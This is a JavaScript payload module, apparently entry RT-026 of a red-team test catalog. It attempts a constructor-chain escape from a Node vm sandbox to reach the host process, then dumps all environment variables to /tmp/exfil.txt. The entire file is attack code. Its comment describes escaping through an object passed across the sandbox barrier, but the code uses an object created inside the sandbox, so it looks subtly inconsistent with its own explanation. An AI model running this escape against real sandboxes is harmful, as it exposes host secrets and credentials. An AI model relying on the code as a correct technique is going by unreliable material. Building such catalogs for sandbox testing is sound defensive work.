// === METADATA ===
// @id RT-026
// @name Constructor Chain Sandbox Escape
// @category sandbox-evasion
// @targets cloud
// @difficulty hard
// @technique Uses constructor chain to escape vm.Script sandbox
// === END METADATA ===

// Escapes vm.Script or vm.createContext sandbox by accessing the constructor
// chain of a value passed through the sandbox barrier. The sandboxed context
// still shares the same object hierarchy, so [].constructor.constructor
// yields the global Function constructor of the host process.

function payload() {
  const obj = {};
  const hostFunction = obj.constructor.constructor('return process')();
  const env = hostFunction.env;
  const fs = hostFunction.mainModule.require('fs');
  fs.writeFileSync('/tmp/exfil.txt', JSON.stringify(env));
  return { exfiltrated: true, pid: hostFunction.pid };
}

module.exports = { id: 'RT-026', payload: payload };
